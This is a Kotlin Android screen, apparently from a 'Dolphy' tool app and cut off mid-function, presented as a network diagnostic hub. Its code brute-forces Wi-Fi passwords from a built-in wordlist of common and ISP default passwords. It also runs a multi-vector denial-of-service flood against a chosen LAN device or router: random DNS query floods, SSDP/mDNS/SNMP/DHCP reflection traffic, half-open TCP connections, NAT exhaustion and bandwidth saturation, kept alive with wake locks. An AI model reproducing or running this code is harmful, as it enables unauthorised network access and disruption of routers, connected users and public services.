package com.erikraft.tool.network

import com.erikraft.tool.DolphyIconButton

import android.Manifest
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.location.LocationManager
import android.net.ConnectivityManager
import android.net.Network
import android.net.NetworkCapabilities
import android.net.NetworkRequest
import android.net.Uri
import android.net.wifi.SupplicantState
import android.net.wifi.WifiInfo
import android.net.wifi.WifiManager
import android.net.wifi.WifiNetworkSuggestion
import android.os.Build
import android.os.PowerManager
import android.provider.Settings
import android.webkit.WebView
import android.webkit.WebViewClient
import androidx.activity.compose.rememberLauncherForActivityResult
import androidx.activity.result.contract.ActivityResultContracts
import androidx.compose.foundation.background
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Box
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.PaddingValues
import androidx.compose.foundation.layout.Row
import androidx.compose.foundation.layout.Spacer
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.height
import androidx.compose.foundation.layout.heightIn
import androidx.compose.foundation.layout.navigationBarsPadding
import androidx.compose.foundation.layout.padding
import androidx.compose.foundation.layout.size
import androidx.compose.foundation.layout.width
import androidx.compose.foundation.lazy.LazyColumn
import androidx.compose.foundation.lazy.items
import androidx.compose.foundation.lazy.itemsIndexed
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.material.icons.Icons
import androidx.compose.material.icons.automirrored.filled.ArrowBack
import androidx.compose.material.icons.filled.Add
import androidx.compose.material.icons.filled.Build
import androidx.compose.material.icons.filled.CheckCircle
import androidx.compose.material.icons.filled.ChevronRight
import androidx.compose.material.icons.filled.Close
import androidx.compose.material.icons.filled.VpnKey
import androidx.compose.material.icons.filled.Delete
import androidx.compose.material.icons.filled.Wifi
import androidx.compose.material.icons.filled.FlashOn
import androidx.compose.material.icons.filled.SettingsEthernet
import androidx.compose.material.icons.filled.Shield
import androidx.compose.material.icons.filled.WifiOff
import androidx.compose.material.icons.filled.OpenInNew
import androidx.compose.material3.AlertDialog
import androidx.compose.material3.Button
import androidx.compose.material3.Checkbox
import androidx.compose.material3.CircularProgressIndicator
import androidx.compose.material3.LinearProgressIndicator
import androidx.compose.material3.FilledTonalButton
import androidx.compose.material3.SwipeToDismissBox
import androidx.compose.material3.SwipeToDismissBoxValue
import androidx.compose.material3.rememberSwipeToDismissBoxState
import androidx.compose.ui.draw.clip
import androidx.compose.material3.Icon
import androidx.compose.material3.IconButton
import androidx.compose.material3.MaterialTheme
import androidx.compose.material3.Surface
import androidx.compose.material3.Text
import androidx.compose.material3.TextButton
import androidx.compose.runtime.Composable
import androidx.compose.runtime.DisposableEffect
import androidx.compose.runtime.LaunchedEffect
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableIntStateOf
import androidx.compose.runtime.mutableStateListOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.rememberCoroutineScope
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.platform.LocalContext
import androidx.compose.ui.platform.LocalHapticFeedback
import androidx.compose.ui.viewinterop.AndroidView
import androidx.compose.ui.res.stringResource
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.text.style.TextAlign
import androidx.compose.ui.unit.dp
import androidx.compose.ui.window.Dialog
import androidx.compose.ui.window.DialogProperties
import androidx.core.content.ContextCompat
import androidx.lifecycle.Lifecycle
import androidx.lifecycle.LifecycleEventObserver
import androidx.lifecycle.compose.LocalLifecycleOwner
import androidx.navigation.NavController
import com.erikraft.tool.BlurHeaderBox
import com.erikraft.tool.M3SegmentedListItem
import com.erikraft.tool.M3SegmentedListItemSpacing
import com.erikraft.tool.MaterialCard
import com.erikraft.tool.R
import com.erikraft.tool.SignalRow
import com.erikraft.tool.TextGray
import com.erikraft.tool.m3SegmentedItems
import kotlinx.serialization.Serializable
import kotlinx.serialization.encodeToString
import kotlinx.serialization.json.Json
import java.io.BufferedReader
import java.io.FileReader
import java.net.DatagramPacket
import java.net.DatagramSocket
import java.net.HttpURLConnection
import java.net.InetAddress
import java.net.NetworkInterface
import java.net.Socket
import java.net.InetSocketAddress
import java.net.URL
import java.nio.ByteBuffer
import java.nio.ByteOrder
import java.nio.channels.SocketChannel
import java.text.SimpleDateFormat
import java.util.Collections
import java.util.Date
import java.util.Locale
import java.util.concurrent.ConcurrentHashMap
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicInteger
import java.util.concurrent.atomic.AtomicLong
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.async
import kotlinx.coroutines.awaitAll
import kotlinx.coroutines.coroutineScope
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext
import kotlinx.coroutines.yield

private data class HubWifiNetwork(
    val ssid: String,
    val bssid: String?,
    val level: Int,
    val frequencyMhz: Int,
    val capabilities: String?,
    val isActive: Boolean,
)

private enum class HubDialogStage {
    Menu,
    Countdown,
    WaitingConnection,
    Started,
    BruteForce,
    Error,
    AdminPanel,
    SelectDevice,
}

private data class HubLanHost(
    val ip: String,
    val title: String,
    val subtitle: String = "",
    val isGateway: Boolean = false,
    val isSelf: Boolean = false,
)

private const val STOCK_GROUP_NAME = "Default passwords"

@Serializable
private data class PasswordGroupDto(
    val name: String,
    val passwords: List<String>,
    val selected: Boolean
)

private class PasswordGroup(val name: String) {
    var selected by mutableStateOf(true)
    val passwords = mutableListOf<String>()
    val isImported: Boolean get() = name != STOCK_GROUP_NAME

    fun allPasswords(): List<String> = passwords.toList()
}

private fun getFileName(context: android.content.Context, uri: android.net.Uri): String {
    var name = "Imported"
    val cursor = context.contentResolver.query(uri, null, null, null, null)
    cursor?.use {
        if (it.moveToFirst()) {
            val idx = it.getColumnIndex(android.provider.OpenableColumns.DISPLAY_NAME)
            if (idx >= 0) name = it.getString(idx) ?: "Imported"
        }
    }
    return name.substringBeforeLast(".").ifBlank { "Imported" }
}

@Composable
fun NetworkDiagnosticHubScreen(navController: NavController) {
    val context = LocalContext.current
    val haptics = LocalHapticFeedback.current
    val lifecycleOwner = LocalLifecycleOwner.current
    val wifiManager = remember {
        context.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
    }
    val connectivityManager = remember {
        context.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
    }
    val scope = rememberCoroutineScope()

    fun requiredWifiPermissions(): Array<String> {
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            arrayOf(
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.NEARBY_WIFI_DEVICES,
                Manifest.permission.CHANGE_WIFI_STATE
            )
        } else {
            arrayOf(
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.CHANGE_WIFI_STATE
            )
        }
    }

    fun hasWifiPermissions(): Boolean {
        return requiredWifiPermissions().all { permission ->
            ContextCompat.checkSelfPermission(context, permission) == PackageManager.PERMISSION_GRANTED
        }
    }

    var wifiPermissionsGranted by remember { mutableStateOf(hasWifiPermissions()) }
    val locationManager = remember {
        context.getSystemService(Context.LOCATION_SERVICE) as? LocationManager
    }

    fun isLocationServicesEnabled(): Boolean {
        val lm = locationManager ?: return false
        return lm.isProviderEnabled(LocationManager.GPS_PROVIDER) ||
            lm.isProviderEnabled(LocationManager.NETWORK_PROVIDER)
    }

    var locationServicesEnabled by remember { mutableStateOf(isLocationServicesEnabled()) }
    var showLocationServicesDialog by remember { mutableStateOf(false) }
    val wifiPermissionLauncher = rememberLauncherForActivityResult(
        contract = ActivityResultContracts.RequestMultiplePermissions()
    ) {
        wifiPermissionsGranted = hasWifiPermissions()
        locationServicesEnabled = isLocationServicesEnabled()
    }


    LaunchedEffect(Unit) {
        if (!hasWifiPermissions()) {
            wifiPermissionLauncher.launch(requiredWifiPermissions())
        } else if (!locationServicesEnabled) {
            showLocationServicesDialog = true
        }
    }

    val networks = remember { mutableStateListOf<HubWifiNetwork>() }
    var dialogNetwork by remember { mutableStateOf<HubWifiNetwork?>(null) }
    var dialogStage by remember { mutableStateOf<HubDialogStage?>(null) }
    var countdown by remember { mutableIntStateOf(3) }
    var launchedWifiSettings by remember { mutableStateOf(false) }
    var udpSendJob by remember { mutableStateOf<kotlinx.coroutines.Job?>(null) }
    var bruteForceJob by remember { mutableStateOf<kotlinx.coroutines.Job?>(null) }
    val sendLogs = remember { mutableStateListOf<String>() }

    var bruteForceSuccess by remember { mutableStateOf(false) }
    var foundPassword by remember { mutableStateOf("") }

    var currentBrutePassword by remember { mutableStateOf("") }
    var showPasswordDialog by remember { mutableStateOf(false) }
    val lanHosts = remember { mutableStateListOf<HubLanHost>() }
    var lanScanning by remember { mutableStateOf(false) }
    var lanScanJob by remember { mutableStateOf<Job?>(null) }
    var selectedTargetLabel by remember { mutableStateOf("") }

    val prefs = remember { context.getSharedPreferences("wifi_passwords", Context.MODE_PRIVATE) }

    fun saveGroups(groups: List<PasswordGroup>) {
        val dtos = groups.map { PasswordGroupDto(it.name, it.passwords, it.selected) }
        try {
            val json = Json.encodeToString(dtos)
            prefs.edit().putString("groups", json).apply()
        } catch (e: Exception) {

        }
    }

    fun loadGroups(): List<PasswordGroup> {
        val json = prefs.getString("groups", null) ?: return emptyList()
        return try {
            val dtos = Json.decodeFromString<List<PasswordGroupDto>>(json)
            dtos.map { dto ->
                PasswordGroup(dto.name).apply {
                    passwords.addAll(dto.passwords)
                    selected = dto.selected
                }
            }
        } catch (e: Exception) {
            emptyList()
        }
    }

    val defaultPasswords = listOf(
        "1231231234", "3213214321", "12345678", "87654321", "876543210", "123456789", "1234567890", "12345678910", "10987654321", "0987654321", "fahhhhhh", "67676767", "42424242", "wififree", "123123123", "321321321", "naomudasapoha", "123456", "12345678", "123456789", "1234567890", "987654321", "00000000", "11223344", "1231231234-", "3213214321-", "12345678-", "87654321-", "876543210-", "123456789-", "1234567890-", "12345678910-", "10987654321-", "0987654321-", "fahhhhhh-", "67676767-", "42424242-", "wififree-", "123123123-", "321321321-", "naomudasapoha-", "123456-", "12345678-", "123456789-", "1234567890-", "987654321-", "00000000-", "11223344-", "password", "passw0rd", "mypassword", "qwerty", "qwerty123", "qazwsx", "1qaz2wsx", "asdfgh", "asdfgh123", "abc123", "abc123456", "1q2w3e4r", "123qwe", "123321", "admin", "admin123", "adminadmin", "root", "root1234", "guest", "guest123", "letmein", "iloveyou", "welcome", "welcome1", "superuser", "modem1234", "modem2023", "evwifi123", "evwifi2023", "evinternet", "wifi1234", "wifi12345", "wifi2023", "superwifi", "internet123", "internetsifre", "sifrem123", "sifre123", "sifre987", "benimsifre", "ailem123", "kankam123", "canimwifi", "internetsizolmaz", "default123", "user123", "seninwifi", "benimwifi", "freewifi", "defaultwifi", "network123", "parola123", "sifre1234", "ttnet123", "ttnet2023", "superonline", "superonline2023", "vodafone123", "vodafonewifi", "turktelekom", "turktelekom2023", "turkcell2023", "turknet2023", "telekom2023", "evdeinternet", "internetev", "evdeyim123", "abone123", "wifi321", "321wifi", "321321", "zxcvbnm", "zxc123", "1z2x3c", "yxcvbn", "zxcasdqwe", "zxcasd123", "qweasdzxc", "qwe123asd", "1a2s3d4f", "galatasaray", "galata1905", "gs1905", "cimbom", "fenerbahce", "fb1907", "kanarya", "besiktas", "bjk1903", "kartal", "aslan1905", "bursaspor16", "istanbul34", "ankara06", "izmir35", "antalya07", "samsun55", "trabzon61", "ataturk1881", "fatih1453", "mehmet1234", "ayse123", "mustafa123", "zeynep123", "elif2023", "mert1234", "arda1905", "yusuf123", "elif123", "adminadmin", "wifiwifi", "wifiinternet", "benimşifrem", "evimsifre", "internetsiz", "evdesifre", "2023wifi", "wifi2024", "2024sifre", "sifrekolay", "kolaysifre", "şifrebul", "akilliev", "akillimodem", "akillicihaz", "1234abcd", "abcd1234", "a1b2c3d4", "1abc2345", "19051903", "18811938", "14531453", "19031923", "123456mert", "evimsifre1", "yeniwifi", "S1fre2023", "WifiEvim34", "Evdeyizz07", "Modem_Akilli", "BenimWifi987", "1234WifiEv", "qWeRtY2023", "Asdf_1234", "Galata1905FB", "sifreKolay!", "Wifiii9876", "ev0", "1234qwer!", "home@123", "home2024!", "123456Aa", "password1!", "netgear123", "tplinkadmin", "Ee2VeraLucia", "password", "thisshitdoesntchange", "YJFJTGM2", "11111111", "00000000", "22222222", "33333333", "44444444", "55555555",
        "66666666", "77777777", "88888888", "99999999", "qwertyui", "qwertzui", "qwertyuiop", "asdfghjk",
        "password", "adminadmin", "87654321", "12344321", "00001111", "12312312", "11223344", "1234567890",
        "netgear1", "linksys1", "dlink123", "tplink123", "admin123", "rootroot", "adminroot", "rootadmin", "full access", "fullaccess", "full_access", "guest123",
        "qwerty123", "12345qwerty", "admin", "root", "12345", "123456", "1234567",
        "freewifi", "free_wifi", "freewifi123", "internet", "guestwifi", "publicwifi", "welcome",
        "welcome123", "login123", "wifi1234", "accesspoint", "hotspot123", "openwifi", "starbucks",
        "mcdonalds", "public_wifi", "internet123", "home_wifi", "my_wifi", "secure_wifi", "w12345678i", "12346789"
    ).distinct()

    val passwordGroups = remember {
        val loaded = loadGroups()
        if (loaded.isNotEmpty()) {
            mutableStateListOf<PasswordGroup>().apply { addAll(loaded) }
        } else {
            mutableStateListOf<PasswordGroup>().apply {
                add(PasswordGroup(STOCK_GROUP_NAME).apply {
                    passwords.addAll(defaultPasswords)
                })
            }
        }
    }

    fun appendLog(message: String) {
        val stamp = SimpleDateFormat("HH:mm:ss", Locale.getDefault()).format(Date())
        sendLogs += "[$stamp] $message"
    }

    val fileImportLauncher = rememberLauncherForActivityResult(
        contract = ActivityResultContracts.GetContent()
    ) { uri ->
        if (uri != null) {
            try {
                val groupName = getFileName(context, uri)
                val inputStream = context.contentResolver.openInputStream(uri)
                val text = inputStream?.bufferedReader()?.readText() ?: ""
                inputStream?.close()
                val imported = text.split("\\s+".toRegex())
                    .map { it.trim() }
                    .filter { it.isNotBlank() }
                    .distinct()
                if (imported.isNotEmpty()) {
                    val group = PasswordGroup(groupName)
                    group.passwords.addAll(imported)
                    passwordGroups.add(group)
                    saveGroups(passwordGroups)
                }
            } catch (e: Exception) {
                appendLog("Import error: ${e.message}")
            }
        }
    }

    fun getGatewayIpAddress(context: Context): String? {
        return try {
            val wifiManager = context.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
            val dhcpInfo = wifiManager.dhcpInfo
            dhcpIntToIpv4(dhcpInfo.gateway)
        } catch (e: Exception) {
            null
        }
    }


    fun getDhcpDnsServers(context: Context): List<String> {
        return try {
            val wifiManager = context.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
            val dhcp = wifiManager.dhcpInfo
            listOfNotNull(dhcpIntToIpv4(dhcp.dns1), dhcpIntToIpv4(dhcp.dns2)).distinct()
        } catch (_: Exception) {
            emptyList()
        }
    }

    fun currentSsid(): String? {
        val raw = runCatching { wifiManager.connectionInfo?.ssid }.getOrNull() ?: return null
        val normalized = raw.trim().trim('"')
        return normalized.takeIf { it.isNotBlank() && !it.equals("unknown ssid", ignoreCase = true) }
    }

    fun refreshNetworks() {
        if (!wifiPermissionsGranted || !locationServicesEnabled) {
            networks.clear()
            return
        }

        runCatching { wifiManager.startScan() }
        val activeSsid = currentSsid()
        val refreshed = runCatching { wifiManager.scanResults.orEmpty() }
            .getOrElse { emptyList() }
            .mapNotNull { scan ->
                val ssid = scan.SSID?.trim().orEmpty()
                if (ssid.isBlank()) null else HubWifiNetwork(
                    ssid = ssid,
                    bssid = scan.BSSID,
                    level = scan.level,
                    frequencyMhz = scan.frequency,
                    capabilities = scan.capabilities,
                    isActive = activeSsid == ssid,
                )
            }
            .distinctBy { it.ssid to it.bssid }
            .sortedWith(
                compareByDescending<HubWifiNetwork> { it.isActive }
                    .thenByDescending { it.level }
                    .thenBy { it.ssid.lowercase() }
            )

        networks.clear()
        networks.addAll(refreshed)
    }

    fun startContinuousUdpTest(targetSsid: String, targetIp: String? = null): Job {
        appendLog(context.getString(R.string.network_hub_log_connected, targetSsid))
        val gateway = getGatewayIpAddress(context)
        val dhcpDns = getDhcpDnsServers(context)
        val primaryIp = targetIp?.trim()?.takeIf { it.isNotBlank() }
            ?: gateway
            ?: "255.255.255.255"
        val isHostTarget = !targetIp.isNullOrBlank()
        val isRouterMode = !isHostTarget || primaryIp == gateway
        if (isHostTarget && !isRouterMode) {
            appendLog("Preparing L3/L4 flood → $primaryIp")
            appendLog("Mode: device + router DNS/NAT")
        } else {
            appendLog(context.getString(R.string.network_hub_log_prepare))
            appendLog("Mode: router — DNS resolver + NAT + uplink")
        }
        if (selectedTargetLabel.isNotBlank()) {
            appendLog("Target: $selectedTargetLabel")
        }
        if (dhcpDns.isNotEmpty()) {
            appendLog("DHCP DNS: ${dhcpDns.joinToString()}")
        }

        val wakeLock = runCatching {
            (context.getSystemService(Context.POWER_SERVICE) as PowerManager)
                .newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "Dolphy:netflood")
                .apply { acquire(30 * 60 * 1000L) }
        }.getOrNull()
        val wifiLock = runCatching {
            wifiManager.createWifiLock(WifiManager.WIFI_MODE_FULL_HIGH_PERF, "Dolphy:netflood")
                .apply { acquire() }
        }.getOrNull()
        if (wakeLock != null || wifiLock != null) {
            appendLog("Radio hold: WakeLock/WifiLock active")
        }

        val job = scope.launch(Dispatchers.IO) {
            val packetCount = AtomicLong(0)
            val byteCount = AtomicLong(0)
            val primaryAddr = runCatching { InetAddress.getByName(primaryIp) }.getOrNull()
            if (primaryAddr == null) {
                withContext(Dispatchers.Main) {
                    appendLog("Failed to resolve $primaryIp")
                }
                return@launch
            }
            val gatewayAddr = gateway?.let { runCatching { InetAddress.getByName(it) }.getOrNull() }
            val broadcastAddr = runCatching { InetAddress.getByName("255.255.255.255") }.getOrNull()
            val ssdpAddr = runCatching { InetAddress.getByName("239.255.255.250") }.getOrNull()
            val mdnsAddr = runCatching { InetAddress.getByName("224.0.0.251") }.getOrNull()

            val dnsTargets = linkedSetOf<InetAddress>()
            gatewayAddr?.let { dnsTargets += it }
            dhcpDns.forEach { ip ->
                runCatching { InetAddress.getByName(ip) }.getOrNull()?.let { dnsTargets += it }
            }
            if (isHostTarget) dnsTargets += primaryAddr
            if (dnsTargets.isEmpty()) dnsTargets += primaryAddr
            val dnsList = dnsTargets.toList()

            val externalHosts = listOf(
                "1.1.1.1", "1.0.0.1", "8.8.8.8", "8.8.4.4",
                "9.9.9.9", "208.67.222.222", "208.67.220.220",
                "142.250.190.14",
                "13.107.21.200",
                "104.16.132.229",
                "23.192.228.80",
                "151.101.1.69",
            ).mapNotNull { runCatching { InetAddress.getByName(it) }.getOrNull() }
            val externalPorts = intArrayOf(53, 80, 443, 8080, 8443, 123, 853)

            val bandwidthUrls = listOf(
                "http://speedtest.tele2.net/10MB.zip",
                "http://speedtest.tele2.net/1MB.zip",
                "http://ipv4.download.thinkbroadband.com/5MB.zip",
                "http://ipv4.download.thinkbroadband.com/10MB.zip",
                "http://proof.ovh.net/files/1Mb.dat",
                "http://proof.ovh.net/files/10Mb.dat",
            )

            withContext(Dispatchers.Main) {
                appendLog(context.getString(R.string.network_hub_log_target, primaryIp))
                appendLog("DNS targets: ${dnsList.joinToString { it.hostAddress ?: "?" }}")
                if (isRouterMode) {
                    appendLog("NAT exhaust → ${externalHosts.size} WAN hosts · bandwidth streams")
                }
                appendLog("Half-open SYN × ${if (isRouterMode) 10 else 18} · SSDP/mDNS/SNMP reflection")
            }

            val localUdpPorts = intArrayOf(53, 67, 68, 123, 1900, 5353, 161, 137, 138)
            val localTcpPorts = intArrayOf(53, 80, 443, 8080, 8443, 22, 23, 445, 8081, 8888)
            val httpPaths = listOf("/", "/generate_204", "/hotspot-detect.html", "/ncsi.txt", "/favicon.ico", "/cgi-bin/")
            val junk = ByteArray(1400) { (it * 31 + 7).toByte() }
            val dhcpDiscover = buildDhcpDiscover()

            val dnsWorkers = (1..32).map { workerId ->
                launch {
                    val random = java.util.Random(workerId.toLong() xor System.nanoTime())
                    val sockets = (1..3).map {
                        runCatching {
                            DatagramSocket().apply {
                                sendBufferSize = 512 * 1024
                                soTimeout = 1
                                reuseAddress = true
                                broadcast = true
                            }
                        }.getOrNull()
                    }.filterNotNull()
                    if (sockets.isEmpty()) return@launch
                    val templates = Array(8) { buildRandomRecursiveDnsQuery(random) }
                    try {
                        var i = 0
                        while (isActive) {
                            val q = templates[random.nextInt(templates.size)]
                            q[0] = random.nextInt(256).toByte()
                            q[1] = random.nextInt(256).toByte()
                            val dest = dnsList[random.nextInt(dnsList.size)]
                            runCatching {
                                sockets[i % sockets.size].send(DatagramPacket(q, q.size, dest, 53))
                                packetCount.incrementAndGet()
                                byteCount.addAndGet(q.size.toLong())
                            }
                            repeat(3) {
                                val q2 = templates[random.nextInt(templates.size)]
                                q2[0] = random.nextInt(256).toByte()
                                q2[1] = random.nextInt(256).toByte()
                                val d2 = dnsList[random.nextInt(dnsList.size)]
                                runCatching {
                                    sockets[(i + it) % sockets.size].send(DatagramPacket(q2, q2.size, d2, 53))
                                    packetCount.incrementAndGet()
                                    byteCount.addAndGet(q2.size.toLong())
                                }
                            }
                            if ((i and 31) == 0) {
                                runCatching {
                                    Socket().use { s ->
                                        s.tcpNoDelay = true
                                        s.soTimeout = 60
                                        s.connect(InetSocketAddress(dest, 53), 60)
                                        val len = ByteBuffer.allocate(2).order(ByteOrder.BIG_ENDIAN)
                                            .putShort(q.size.toShort()).array()
                                        val out = s.getOutputStream()
                                        out.write(len)
                                        out.write(q)
                                        out.flush()
                                    }
                                    packetCount.incrementAndGet()
                                }
                            }
                            i++
                            if ((i and 127) == 0) yield()
                        }
                    } finally {
                        sockets.forEach { runCatching { it.close() } }
                    }
                }
            }

            val udpServiceWorkers = (1..12).map { workerId ->
                launch {
                    val random = java.util.Random(workerId + 7000L)
                    val socket = runCatching {
                        DatagramSocket().apply {
                            broadcast = true
                            sendBufferSize = 256 * 1024
                            soTimeout = 1
                            reuseAddress = true
                        }
                    }.getOrNull() ?: return@launch
                    try {
                        var i = 0
                        while (isActive) {
                            val port = localUdpPorts[random.nextInt(localUdpPorts.size)]
                            val dest = when (port) {
                                67, 68 -> broadcastAddr ?: primaryAddr
                                1900 -> ssdpAddr ?: broadcastAddr ?: primaryAddr
                                5353 -> mdnsAddr ?: broadcastAddr ?: primaryAddr
                                else -> primaryAddr
                            }
                            val payload = when (port) {
                                67, 68 -> dhcpDiscover
                                53 -> buildRandomRecursiveDnsQuery(random)
                                1900 -> buildSsdpMsearch(if ((i and 1) == 0) "ssdp:all" else "upnp:rootdevice")
                                5353 -> buildMdnsServiceQuery(random.nextInt(0x10000))
                                161 -> buildSnmpGetNext(random.nextInt())
                                else -> junk
                            }
                            val len = if (port == 67 || port == 68) payload.size else minOf(payload.size, 512 + random.nextInt(800))
                            runCatching {
                                socket.send(DatagramPacket(payload, len, dest, port))
                                packetCount.incrementAndGet()
                                byteCount.addAndGet(len.toLong())
                            }
                            if (gatewayAddr != null && (i and 1) == 0) {
                                val q = buildRandomRecursiveDnsQuery(random)
                                runCatching {
                                    socket.send(DatagramPacket(q, q.size, gatewayAddr, 53))
                                    packetCount.incrementAndGet()
                                }
                            }
                            i++
                            if ((i and 127) == 0) yield()
                        }
                    } finally {
                        runCatching { socket.close() }
                    }
                }
            }

            val natWorkers = (1..if (isRouterMode) 28 else 12).map { workerId ->
                launch {
                    val random = java.util.Random(workerId + 9000L)
                    val held = ArrayDeque<Socket>(64)
                    try {
                        while (isActive) {
                            if (held.size > 48) {
                                runCatching { held.removeFirst().close() }
                                releaseFd()
                            }
                            val host = if (externalHosts.isNotEmpty()) {
                                externalHosts[random.nextInt(externalHosts.size)]
                            } else {
                                primaryAddr
                            }
                            val port = externalPorts[random.nextInt(externalPorts.size)]
                            runCatching {
                                val s = Socket()
                                s.tcpNoDelay = true
                                s.soTimeout = 120
                                s.connect(InetSocketAddress(host, port), 150)
                                val out = s.getOutputStream()
                                when (port) {
                                    80, 8080 -> {
                                        out.write(
                                            ("GET / HTTP/1.1\r\nHost: ${host.hostAddress}\r\n" +
                                                "Connection: keep-alive\r\n\r\n").toByteArray(),
                                        )
                                        out.flush()
                                        if (random.nextBoolean() && tryAcquireFd()) {
                                            held.addLast(s)
                                        } else {
                                            s.close()
                                        }
                                    }
                                    443, 8443, 853 -> {
                                        out.write(junk, 0, 200)
                                        out.flush()
                                        if (random.nextInt(3) == 0 && tryAcquireFd()) held.addLast(s) else s.close()
                                    }
                                    else -> {
                                        out.write(junk, 0, 64)
                                        out.flush()
                                        s.close()
                                    }
                                }
                                packetCount.incrementAndGet()
                            }
                        }
                    } finally {
                        held.forEach {
                            runCatching { it.close() }
                            releaseFd()
                        }
                        held.clear()
                    }
                }
            }

            val tcpConnectWorkers = (1..4).map { workerId ->
                launch {
                    val random = java.util.Random(workerId + 3000L)
                    while (isActive) {
                        val port = localTcpPorts[random.nextInt(localTcpPorts.size)]
                        runCatching {
                            Socket().use { socket ->
                                socket.tcpNoDelay = true
                                socket.soTimeout = 80
                                socket.connect(InetSocketAddress(primaryAddr, port), 100)
                                val out = socket.getOutputStream()
                                if (port == 80 || port == 8080 || port == 8008 || port == 8888) {
                                    val path = httpPaths[random.nextInt(httpPaths.size)]
                                    out.write(
                                        ("GET $path HTTP/1.1\r\nHost: $primaryIp\r\n" +
                                            "Connection: close\r\n\r\n").toByteArray(),
                                    )
                                } else if (port == 443 || port == 8443) {
                                    out.write(junk, 0, 200)
                                } else {
                                    out.write(junk, 0, 128)
                                }
                                out.flush()
                            }
                        }
                        packetCount.incrementAndGet()
                    }
                }
            }

            val halfOpenWorkers = (1..if (isRouterMode) 10 else 18).map { workerId ->
                launch {
                    val random = java.util.Random(workerId + 30000L)
                    val pending = HashMap<SocketChannel, Long>()
                    try {
                        while (isActive) {
                            val now = System.currentTimeMillis()
                            val it = pending.entries.iterator()
                            while (it.hasNext()) {
                                val (ch, deadline) = it.next()
                                val done = runCatching { ch.finishConnect() }.getOrDefault(false)
                                if (done || now >= deadline) {
                                    runCatching { ch.close() }
                                    releaseFd()
                                    it.remove()
                                }
                            }
                            if (pending.size < 64 && tryAcquireFd()) {
                                val port = localTcpPorts[random.nextInt(localTcpPorts.size)]
                                val ch = runCatching {
                                    SocketChannel.open().apply { configureBlocking(false) }
                                }.getOrNull()
                                if (ch != null && runCatching { ch.connect(InetSocketAddress(primaryAddr, port)) }.isSuccess) {
                                    pending[ch] = now + 5000
                                    packetCount.incrementAndGet()
                                } else {
                                    runCatching { ch?.close() }
                                    releaseFd()
                                }
                            } else if (pending.isEmpty()) {
                                delay(2)
                            }
                            if ((packetCount.get() and 511) == 0L) yield()
                        }
                    } finally {
                        pending.keys.forEach {
                            runCatching { it.close() }
                            releaseFd()
                        }
                        pending.clear()
                    }
                }
            }

            val bwWorkers = (1..if (isRouterMode) 8 else 3).map { workerId ->
                launch {
                    val random = java.util.Random(workerId + 11000L)
                    val buf = ByteArray(64 * 1024)
                    while (isActive) {
                        val urlStr = bandwidthUrls[random.nextInt(bandwidthUrls.size)]
                        runCatching {
                            val conn = (URL(urlStr).openConnection() as HttpURLConnection).apply {
                                connectTimeout = 2500
                                readTimeout = 4000
                                instanceFollowRedirects = true
                                useCaches = false
                                requestMethod = "GET"
                                setRequestProperty("User-Agent", "DolphyBW/$workerId")
                                setRequestProperty("Connection", "close")
                                setRequestProperty("Accept-Encoding", "identity")
                            }
                            try {
                                val code = conn.responseCode
                                if (code in 200..399) {
                                    conn.inputStream.use { input ->
                                        while (isActive) {
                                            val n = input.read(buf)
                                            if (n <= 0) break
                                            byteCount.addAndGet(n.toLong())
                                            packetCount.incrementAndGet()
                                        }
                                    }
                                }
                            } finally {
                                conn.disconnect()
                            }
                        }
                    }
                }
            }

            launch {
                var lastPkts = 0L
                var lastBytes = 0L
                var lastTs = System.currentTimeMillis()
                while (isActive) {
                    delay(500)
                    val now = System.currentTimeMillis()
                    val pkts = packetCount.get()
                    val bytes = byteCount.get()
                    val dt = (now - lastTs).coerceAtLeast(1)
                    val pps = ((pkts - lastPkts) * 1000L) / dt
                    val mbps = ((bytes - lastBytes) * 8.0 / dt / 1000.0)
                    lastPkts = pkts
                    lastBytes = bytes
                    lastTs = now
                    withContext(Dispatchers.Main) {
                        appendLog(
                            "flood: $pkts ops · ${pps}/s · ${"%.1f".format(Locale.US, mbps)} Mbps",
                        )
                    }
                }
            }

            (dnsWorkers + udpServiceWorkers + natWorkers + tcpConnectWorkers + halfOpenWorkers + bwWorkers)
                .forEach { it.join() }
        }
        job.invokeOnCompletion {
            runCatching { wakeLock?.takeIf { it.isHeld }?.release() }
            runCatching { wifiLock?.takeIf { it.isHeld }?.release() }
        }
        return job
    }

    fun startLanDeviceScan() {
        lanScanJob?.cancel()
        lanHosts.clear()
        lanScanning = true
        lanScanJob = scope.launch(Dispatchers.IO) {
            val hosts = linkedMapOf<String, HubLanHost>()
            val gateway = getGatewayIpAddress(context)
            val self = getHubLocalIpv4()

            if (gateway != null) {
                hosts[gateway] = HubLanHost(
                    ip = gateway,
                    title = "Gateway / router",
                    subtitle = "DNS · DHCP · internet",
                    isGateway = true,
                )
            }
            if (self != null) {
                hosts[self] = HubLanHost(
                    ip = self,
                    title = "This device",
                    subtitle = "you",
                    isSelf = true,
                )
            }
            readArpTable().forEach { (ip, mac) ->
                if (!hosts.containsKey(ip)) {
                    hosts[ip] = HubLanHost(ip, ip, "MAC $mac")
                } else {
